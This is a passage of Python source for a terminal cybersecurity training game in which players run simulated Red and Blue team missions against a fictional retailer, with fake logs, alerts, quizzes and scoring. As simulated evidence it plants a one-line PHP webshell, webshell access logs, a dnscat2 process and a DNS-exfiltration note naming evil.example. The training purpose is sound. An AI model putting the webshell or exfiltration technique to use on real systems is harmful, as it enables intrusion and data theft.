        mission["debrief"] = f"""DEBRIEF — B2
That pipeline is the single most useful SOC skill there is:
grep to filter, awk to pick a field, sort | uniq -c to count,
sort -nr to rank the worst first. You used it to turn 70 lines of
noise into one attacker IP, one compromised account, one miner,
and one callback to {ip}:{port}.
IOC list so far: IP {ip}, user sarah, PID {pid}, /tmp/.miner
+150 pts."""
    elif mission["id"] == "B3":
        mission["brief"] = mission["brief"].replace("185.220.101.47", ip).replace("kill 1337", f"kill {pid}")
        mission["hints"] = [
            f"iptables -A INPUT -s {ip} -j DROP",
            f"kill {pid}  (check ps aux if you forgot the PID)",
            "passwd -l sarah  — then the report questions will appear.",
        ]
        mission["debrief"] = """DEBRIEF — B3
Contained: IP blocked, miner killed, account locked.
You played both sides of the same night — and this time Blue
investigated the attack YOU actually ran as Red. Same method,
fresh evidence. That's the point: Red teaches you what to look
for, Blue teaches you what to do about it.
Next: B14 — write the incident report for THIS campaign.
+150 pts. Blue Team campaign complete."""

def _setup_b14(sh, camp):
    order = [e["key"] for e in CAMPAIGN_EVENT_ORDER]
    sh.campaign_timeline_order = order
    shuffled = order[:]
    random.Random(camp["attacker_ip"]).shuffle(shuffled)
    sh.campaign_timeline = shuffled
    if "contained" not in camp.get("events_done", []):
        record_campaign_event("contained")

def run_mission(mission, save):
    fs = FS()
    sh = Shell(mission["user"], mission["host"], mission["cwd"], fs)
    sh.side = mission["side"]
    sh.campaign = None
    sh.campaign_ip = "185.220.101.47"
    sh.campaign_pid = 1337
    sh.campaign_port = 4444
    if mission["id"] == "R3":
        fs.put("/home/ghost/loot/creds.txt", "CAPTURED CREDENTIALS (from R2)\n\nsarah@halcyon.shop : Summer2026!\n")
        sh.flags.add("creds_found")
    print("\n" + "=" * 60)
    print(f"{mission['id']} — {mission['side']} — {mission['title']}")
    print("=" * 60)
    print(mission["brief"])
    done = set(save.get("mission_progress", {}).get(mission["id"], []))
    # v0.4: live campaign — Red writes it, Blue investigates it
    camp = None
    if mission["id"] in ("R1", "R2", "R3", "R4", "R5", "B1", "B2", "B3", "B14"):
        camp = get_campaign()
        sh.campaign = camp
        sh.campaign_ip = camp["attacker_ip"]
        sh.campaign_pid = camp["miner_pid"]
        sh.campaign_port = camp["callback_port"]
        if mission["id"] == "R1" and load_campaign() is None:
            camp = new_campaign()
            sh.campaign = camp
            sh.campaign_ip = camp["attacker_ip"]; sh.campaign_pid = camp["miner_pid"]; sh.campaign_port = camp["callback_port"]
            print(f"[campaign] New live campaign — fresh attacker IP {camp['attacker_ip']}, miner PID {camp['miner_pid']}, callback port {camp['callback_port']}. What you do as Red writes the evidence Blue will find.")
        if mission["id"] in ("B1", "B2", "B3"):
            _apply_campaign_blue(mission, camp, fs, sh)
            if camp.get("canned"):
                print("[campaign] No live Red campaign yet — Blue is investigating the canned Halcyon attack (185.220.101.47). Play R1–R3 as Red to make Blue investigate YOUR attack instead.")
            else:
                print(f"[campaign] Live campaign — Blue is investigating the attack Red actually ran (attacker {camp['attacker_ip']}). The old answers will not work here.")
        if mission["id"] == "B14":
            _setup_b14(sh, camp)
    # restore the world-state for objectives already done, so a resumed mission is playable
    if mission["id"] == "R2" and "send" in done:
        fs.put("/home/ghost/loot/creds.txt", "CAPTURED CREDENTIALS (phishing simulator — training only)\n\nsarah@halcyon.shop : Summer2026!\n")
        sh.flags.update({"phish_sent", "creds_found"})
    if mission["id"] == "R3":
        if "ssh" in done:
            sh.flags.add("ssh_in"); sh.host = "halcyon"; sh.user = "sarah"; sh.cwd = "/home/sarah"
        if "root" in done:
            sh.flags.add("got_root"); sh.is_root = True
        if "flag" in done: fs.put("/root/flag.txt", "pwned")
    if mission["id"] == "B1" and "quar" in done:
        if fs.is_file("/home/analyst/inbox/urgent-invoice.eml"):
            fs.put("/home/analyst/quarantine/urgent-invoice.eml", fs.read("/home/analyst/inbox/urgent-invoice.eml")); del fs.files["/home/analyst/inbox/urgent-invoice.eml"]
        sh.flags.add("quarantined")
    if mission["id"] == "B3":
        if "block" in done: sh.flags.add("blocked_ip")
        if "kill" in done: sh.flags.add("killed_miner"); sh.killed.add(getattr(sh, "campaign_pid", 1337))
        if "lock" in done: sh.flags.add("account_locked")
    if mission["id"] == "B4":
        sh.alerts = {
         "AL-101": {"sev": "CRITICAL", "title": "47 failed logins, then a success — sarah, 185.220.101.47", "real": True, "evidence": "auth.log: 47x Failed password for sarah from 185.220.101.47, then Accepted password for sarah from 185.220.101.47 at 23:41.\nCheck it: grep Failed /var/log/auth.log | sort | uniq -c"},
         "AL-102": {"sev": "HIGH", "title": "Workstation curling out to an external IP at 03:00", "real": True, "evidence": "Workstation WS-14 ran curl to 91.203.66.8 at 03:00, outside work hours. No ticket, no user at the desk.\nCheck it: ss -tuna for the connection, ps aux for the process."},
         "AL-103": {"sev": "MEDIUM", "title": "Admin login from a new city — mike, Lisbon", "real": False, "evidence": "Mike Okafor logged in from Lisbon, Portugal. He is on holiday there this week (see HR calendar), MFA passed, normal hours for him.\nA new location alone is NOT an attack — check WHO and whether they travel."},
         "AL-104": {"sev": "MEDIUM", "title": "Backup job running as root at 02:00", "real": False, "evidence": "Same backup job, same time (02:00), every night for 6 months. Runs as root by design. No new files, no network calls."},
         "AL-105": {"sev": "LOW", "title": "Vulnerability scanner hitting the web server", "real": False, "evidence": "Internal scanner 10.0.0.9, scheduled weekly scan, Tuesdays 01:00. Expected traffic — the scan is supposed to probe the server."},
        }
    if mission["id"] == "B5":
        lines = []
        for i in range(9): lines.append(f"Nov 15 02:0{i} halcyon sshd[51{i}]: Accepted password for admin from 10.0.0.12 port 512{i} ssh2")
        for i in range(38): lines.append(f"Nov 15 03:1{i%10} halcyon sshd[61{i}]: Failed password for mike from 91.203.66.8 port 610{i} ssh2")
        lines.append("Nov 15 03:44 halcyon sshd[6199]: Accepted password for mike from 91.203.66.8 port 6144 ssh2")
        fs.put("/var/log/test-auth.log", "\n".join(lines))
    if mission["id"] == "B7":
        import random as _rnd, os as _os
        variant = _os.environ.get("SOC_VARIANT") or _rnd.choice(["A", "B", "C"])
        sh.variant = variant
        if variant == "A":
            sh.variant_ip, sh.variant_user, sh.variant_pid = "91.203.66.8", "mike", 2041
            alines = [f"Nov 15 03:1{i%10} halcyon sshd[71{i}]: Failed password for mike from 91.203.66.8 port 710{i} ssh2" for i in range(60)]
            alines.append("Nov 15 03:52 halcyon sshd[7199]: Accepted password for mike from 91.203.66.8 port 7144 ssh2")
            fs.put("/var/log/auth.log", "\n".join(alines))
            sh.ps_override = PS_OUTPUT.replace("1337", "2041").replace("/tmp/.miner", "/tmp/.miner2").replace("185.220.101.47", "91.203.66.8")
            sh.ss_override = SS_OUTPUT.replace("185.220.101.47:4444", "91.203.66.8:5555")
        elif variant == "B":
            sh.variant_ip, sh.variant_user, sh.variant_pid = "203.0.113.77", "www-data", 2042
            fs.put("/var/log/auth.log", "\n".join(["Nov 15 09:00 halcyon sshd[210]: Accepted password for admin from 10.0.0.12 port 5120 ssh2"] * 5 + ["Nov 15 03:14 halcyon sshd[2041]: Accepted password for sarah from 198.51.100.23 port 51234 ssh2"]))
            fs.put("/var/log/apache2/access.log", "10.0.0.23 - - [15/Nov/2026:09:12:01] \"GET /index.html HTTP/1.1\" 200 5123\n203.0.113.77 - - [15/Nov/2026:02:14:09] \"POST /admin/upload HTTP/1.1\" 200 441\n203.0.113.77 - - [15/Nov/2026:02:14:11] \"GET /var/www/shell.php?cmd=id HTTP/1.1\" 200 88\n203.0.113.77 - - [15/Nov/2026:02:15:02] \"GET /var/www/shell.php HTTP/1.1\" 200 91")
            fs.put("/var/www/shell.php", "<?php system($_GET['cmd']); ?>\n# webshell uploaded via Apache 2.4.49 exploit\n")
            sh.ps_override = PS_OUTPUT.replace("1337", "2042").replace("/tmp/.miner --silent", "/var/www/shell.php").replace("185.220.101.47", "203.0.113.77")
            sh.ss_override = SS_OUTPUT.replace("185.220.101.47:4444", "203.0.113.77:8080")
        else:
            sh.variant_ip, sh.variant_user, sh.variant_pid = "45.148.10.99", "priya", 2043
            alines = [f"Nov 15 04:0{i%10} halcyon sshd[81{i}]: Failed password for priya from 45.148.10.99 port 810{i} ssh2" for i in range(22)]
            alines.append("Nov 15 04:31 halcyon sshd[8199]: Accepted password for priya from 45.148.10.99 port 8144 ssh2")
            fs.put("/var/log/auth.log", "\n".join(alines))
            fs.put("/home/analyst/inbox/password-reset.eml", "From: it-support@halcyon-reset.net\nTo: priya@halcyon.shop\nSubject: Password reset required\n\nClick here to reset: http://halcyon-reset.net/reset\n")
            sh.ps_override = PS_OUTPUT.replace("1337", "2043").replace("/tmp/.miner", "/tmp/.beacon2").replace("185.220.101.47", "45.148.10.99")
            sh.ss_override = SS_OUTPUT.replace("185.220.101.47:4444", "45.148.10.99:9001")
        sh.alerts = {
         "AL-201": {"sev": "CRITICAL", "title": f"Unusual activity — {sh.variant_ip}", "real": True, "evidence": f"Something new is happening tonight. The IP is {sh.variant_ip} — investigate the logs fresh to find how they got in.\nStart: grep Failed /var/log/auth.log  — and if that is empty, check the web log."},
         "AL-202": {"sev": "MEDIUM", "title": "Nightly backup job running as root", "real": False, "evidence": "Same backup job, same time, every night. Legit noise."},
        }

    if mission["id"] == "B8":
        import hashlib as _hl
        alines = [f"Nov 15 05:0{i%10} halcyon sshd[91{i}]: Failed password for sarah from 2001:db8:85a3::8a2e:370:7334 port 710{i} ssh2" for i in range(23)]
        alines.append("Nov 15 05:31 halcyon sshd[9199]: Accepted password for sarah from 2001:db8:85a3::8a2e:370:7334 port 7144 ssh2")
        fs.put("/var/log/auth.log", "\n".join(alines))
        sh.ss6_override = SS6_OUTPUT
    if mission["id"] == "B9":
        dlines = []
        for i in range(12): dlines.append(f"Nov 15 06:0{i} dnsmasq: query[A] www.google.com from 10.0.0.23")
        for i in range(40): dlines.append(f"Nov 15 06:1{i%10} dnsmasq: query[A] a1b2c3d4e5f{i}.evil.example from 10.0.0.14")
        for i in range(8): dlines.append(f"Nov 15 06:2{i} dnsmasq: query[A] mail.halcyon.shop from 10.0.0.23")
        fs.put("/var/log/dns.log", "\n".join(dlines))
        sh.ps_override = PS_OUTPUT.replace("1337", "3041").replace("/tmp/.miner --silent", "/usr/bin/dnscat2 evil.example").replace("185.220.101.47", "198.51.100.23")
    if mission["id"] == "B10":
        import hashlib as _hl2
        bad = "ELF binary — fake malware, C2 185.220.101.47, evil payload, steals passwords\n"
        badhash = _hl2.sha256(bad.encode()).hexdigest()
        fs.dirs.add("/home/analyst/intel"); fs.dirs.add("/backup")
        fs.put("/tmp/invoice.pdf.exe", bad)
        fs.put("/tmp/report.pdf", "%PDF-1.7 legit quarterly report\n")
        fs.put("/home/analyst/intel/hashes.txt", f"{badhash}  MALWARE invoice.pdf.exe (known-bad, seen in 14 incidents)\n9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08  CLEAN report.pdf\n")
        sh.ps_override = PS_OUTPUT.replace("1337", "4041").replace("/tmp/.miner --silent", "/tmp/invoice.pdf.exe").replace("185.220.101.47", "198.51.100.23")
    if mission["id"] == "B11":
        alines = ["Nov 15 09:00 halcyon sshd[210]: Accepted password for sarah from 10.0.0.23 port 5120 ssh2  # London, her laptop",
                  "Nov 15 09:05 halcyon sshd[4491]: Accepted password for sarah from 203.0.113.99 port 6044 ssh2  # Singapore — impossible travel"]
        fs.put("/var/log/auth.log", "\n".join(alines))
        fs.put("/var/log/db.log", "Nov 15 09:06 finance-db: login sarah from 10.0.0.23 (workstation) to finance DB\nNov 15 09:07 finance-db: query SELECT * FROM invoices\n")
        sh.ps_override = PS_OUTPUT.replace("1337", "4042").replace("/tmp/.miner --silent", "/tmp/.beacon 203.0.113.99:4444").replace("185.220.101.47", "203.0.113.99")
    if mission["id"] == "B12":
        fs.dirs.add("/home/sarah/documents"); fs.dirs.add("/backup")
        for n in ("invoices.txt", "customers.csv", "payroll.xlsx"):
            fs.put(f"/home/sarah/{n}.locked", "ENCRYPTED — pay 2 BTC to recover\n")
        fs.put("/home/sarah/README.txt", "Your files are encrypted. Pay 2 bitcoin to 1A2b3C4d5E6f or lose them forever.\nYou have 48 hours.\n")
        fs.put("/backup/invoices-2026-11-14.tar.gz", "clean backup, 2026-11-14\n")
        sh.ps_override = PS_OUTPUT.replace("1337", "5041").replace("/tmp/.miner --silent", "/tmp/.encrypt --all").replace("185.220.101.47", "198.51.100.44")
    if mission["id"] == "B13":
        import random as _rnd2, os as _os2
        variant = _os2.environ.get("SOC_VARIANT") or _rnd2.choice(["H1", "H2", "H3"])
        sh.variant = variant; sh.variant_domain = None
        if variant == "H1":
            sh.variant_ip, sh.variant_user, sh.variant_pid = "198.51.100.23", None, 6041
            sh.ps_override = PS_OUTPUT.replace("1337", "6041").replace("/tmp/.miner --silent", "/tmp/.beacon 198.51.100.23:443").replace("185.220.101.47", "198.51.100.23")
            sh.ss_override = SS_OUTPUT.replace("185.220.101.47:4444", "198.51.100.23:443")
            fs.put("/var/log/auth.log", "\n".join(["Nov 15 09:00 halcyon sshd[210]: Accepted password for admin from 10.0.0.12 port 5120 ssh2"] * 5 + ["Nov 15 03:14 halcyon sshd[2041]: Accepted password for sarah from 198.51.100.23 port 51234 ssh2"]))
        elif variant == "H2":
            sh.variant_ip, sh.variant_user, sh.variant_pid, sh.variant_domain = "198.51.100.99", None, 6042, "data.example"
            dlines = [f"Nov 15 07:0{i} dnsmasq: query[A] q{i}z{i}.data.example from 10.0.0.14" for i in range(18)]
            fs.put("/var/log/dns.log", "\n".join(dlines))
            sh.ps_override = PS_OUTPUT.replace("1337", "6042").replace("/tmp/.miner --silent", "/usr/bin/dnscat2 data.example").replace("185.220.101.47", "198.51.100.99")
        else:
            sh.variant_ip, sh.variant_user, sh.variant_pid = "203.0.113.55", "backup", None
            fs.put("/var/log/auth.log", "Nov 15 08:00 halcyon useradd[6001]: new user: name=backup, UID=1005\nNov 15 08:01 halcyon sudo: backup : TTY=pts/0 ; USER=root ; COMMAND=/bin/bash\nNov 15 08:02 halcyon sshd[6010]: Accepted password for backup from 203.0.113.55 port 6200 ssh2\n")
            sh.ps_override = PS_OUTPUT.replace("/tmp/.miner --silent", "/bin/bash (backup)")
    if mission["id"] == "R5":
        fs.put("/home/ghost/osint/dns-exfil.txt", "DNS exfiltration: hide data in subdomains. dig <chunk>.evil.example — each query carries a chunk to the attacker's DNS server.\nTarget parent domain: evil.example\n")
        fs.put("/var/log/dns.log", "Nov 15 06:10 dnsmasq: query[A] secretdata.evil.example from 10.0.0.5\nNov 15 06:11 dnsmasq: query[A] www.google.com from 10.0.0.23\n")
    if done: print(f"Resumed — you already finished {len(done)}/{len(mission['objectives'])} objectives here.\n")
    show_objectives(mission, done)
    print("Type commands. 'hint' for a full lesson on what to do next and why, 'objectives' to re-list, 'explain <cmd>' to learn a command, 'quit' to leave the mission.\n")
    hint_idx = 0
    # hints carry across quit/resume for an unfinished mission (no quit-to-reset-points loophole); replays start fresh
    hints_in_mission = 0 if mission["id"] in save.get("completed", []) else save.get("mission_hints", {}).get(mission["id"], 0)
    while True:
        try:
            line = input(sh.prompt())
        except (EOFError, KeyboardInterrupt):
            print("\nLeaving mission.")
            return False
        cmd = line.strip()
        if not cmd: continue
        low = cmd.lower()
        if low in ("quit", "exit-mission", "exit"):
            print(f"Mission left — your {len(done)}/{len(mission['objectives'])} objectives here are saved, pick it up again any time.")
            return False
        if low == "hint" or low.startswith("lesson") or low.startswith("learn "):
            # teach the NEXT incomplete objective — what, why, and the command to try
            nxt = None
            for key, text, _ in mission["objectives"]:
                if key not in done: nxt = key; break
            if nxt is None:
                print("\nAll objectives done — no lesson needed. Finish the quiz!\n")
                continue
            # 'lesson <word>' / 'learn <word>' targets a specific objective if named
            if low.startswith("lesson ") or low.startswith("learn "):
                want = low.split(None, 1)[1]
                for key, text, _ in mission["objectives"]:
                    if want in key or want in text.lower(): nxt = key; break
            show_lesson(mission["id"], nxt)
            hints_in_mission += 1; save["hints_used"] = save.get("hints_used", 0) + 1
            save.setdefault("mission_hints", {})[mission["id"]] = hints_in_mission; save_save(save)
            continue
        if low == "objectives":
            show_objectives(mission, done); continue
        out = sh.run(line)
        for o in out: print(o)
        newly = []
        for key, text, check in mission["objectives"]:
            if key not in done:
                try:
                    if check(sh): done.add(key); newly.append((key, text))
                except Exception: pass
        for key, t in newly:
            save.setdefault("mission_progress", {})[mission["id"]] = sorted(done)
            save_save(save)
            print(f"\n  [✓] {t}")
            les = LESSONS.get(mission["id"], {}).get(key)
            if les: print(f"      Why it mattered: {les['why']}")
        if newly: show_objectives(mission, done)
        if len(done) == len(mission["objectives"]):
            break
    # v0.4: Red writes the campaign file; B3 closes it; B14 files the report
    if mission["id"] in ("R1", "R2", "R3", "R4", "R5"):
        record_red(mission["id"], sh)
    if mission["id"] == "B3":
        record_campaign_event("contained")
    if mission["id"] == "B14":
        _c = load_campaign()
        if _c is not None:
            _c["reported"] = True; save_campaign(_c)
    # quiz / report — exact answers (normalised), not substring matches
    print("\n--- CHECK YOUR UNDERSTANDING ---")
    for _quiz in mission.get("quiz", []):
        q, answers, expl = _quiz[0], _quiz[1], _quiz[2]
        mode = _quiz[3] if len(_quiz) > 3 else "any"
        tries = 0
        while True:
            try: ans = input(f"\n{q}\n> ").strip()
            except (EOFError, KeyboardInterrupt): ans = ""
            norm_ans = _norm(ans)
            if mode == "all":
                tokens = set(norm_ans.split())
                ok = all(_norm(a) in tokens or _norm(a).replace("/", "") in tokens for a in answers)
            else:
                ok = norm_ans in [_norm(a) for a in answers]
            if ok:
                print("Correct.")
                break
            tries += 1
            print(f"Not quite — {expl}")
            if tries >= 2:
                print(f"The answer was one of: {', '.join(answers)}")
                break
    if mission["id"] == "B3":
        print("\n--- INCIDENT REPORT (type a line for each) ---")
        qs = ["1. What happened? ", "2. What was the impact? ", "3. What fixed it / what should change? "]
        answers = []
        for q in qs:
            try: a = input(q).strip()
            except (EOFError, KeyboardInterrupt): a = ""
            answers.append(a or "(not answered)")
        print("\n--- YOUR REPORT ---")
        print(f"Incident: Halcyon Black Friday intrusion, 14 Nov 2026")
        print(f"What: {answers[0]}")
        print(f"Impact: {answers[1]}")
        print(f"Fix: {answers[2]}")
        _c = getattr(sh, "campaign", None) or get_campaign()
        print(f"IOC: {_c['attacker_ip']} | {_c['target_user']} | PID {_c['miner_pid']} | /tmp/.miner | {_c['domain']}")
    print("\n" + mission["debrief"])
    earned = max(50, POINTS[mission["id"]] - hints_in_mission * 10)
    save["points"] = save.get("points", 0) + earned
    if mission["id"] not in save["completed"]: save["completed"].append(mission["id"])
    save.get("mission_hints", {}).pop(mission["id"], None)
    save_save(save)
    print(f"\n+{earned} pts  (hints used here: {hints_in_mission})")
    print(f"Total: {save['points']} pts — Rank: {rank_for(save['points'])}")
    print(f"Completed: {', '.join(save['completed'])}")
    try: input("\nPress Enter to return to the menu...")
    except (EOFError, KeyboardInterrupt): pass
    return True

def main():
    save = load_save()
    banner()
    print(f"Welcome back. Progress: {len(save.get('completed', []))}/{len(MISSIONS)} missions, {save.get('points', 0)} pts — {rank_for(save.get('points', 0))}")
    print("Story: Halcyon Ltd, Black Friday weekend. Play RED first, then BLUE — same night, both sides.\n")
    while True:
        print("MISSIONS: (in story order — finish one to unlock the next; finished ones replay)")
        for i, m in enumerate(MISSIONS, 1):
            unlocked = (i == 1) or (MISSIONS[i-2]["id"] in save.get("completed", []))
            tick = "[x]" if m["id"] in save.get("completed", []) else ("[ ]" if unlocked else "[locked]")
            print(f"  {i}. {tick} {m['id']} — {m['side']}: {m['title']}")
        print("  0. Quit")
        try: choice = input(f"\nPick a mission (1-{len(MISSIONS)}, or R1/B2 etc): ").strip().upper()
        except (EOFError, KeyboardInterrupt):
            print("\nSee you on night shift."); return
        if choice in ("0", "Q", "QUIT", "EXIT"): print("See you on night shift."); return
        mission = None
        if choice.isdigit() and 1 <= int(choice) <= len(MISSIONS): mission = MISSIONS[int(choice)-1]
        else:
            for m in MISSIONS:
                if m["id"] == choice: mission = m
        if not mission:
            print(f"Pick 1-{len(MISSIONS)}, or a mission code like R1 or B2.\n"); continue
        idx = MISSIONS.index(mission)
        if idx > 0 and MISSIONS[idx-1]["id"] not in save.get("completed", []):
            print(f"Locked — finish {MISSIONS[idx-1]['id']} ({MISSIONS[idx-1]['title']}) first. The story runs in order: Red first, then Blue.\n")
            continue
        run_mission(mission, save)

if __name__ == "__main__":
    main()
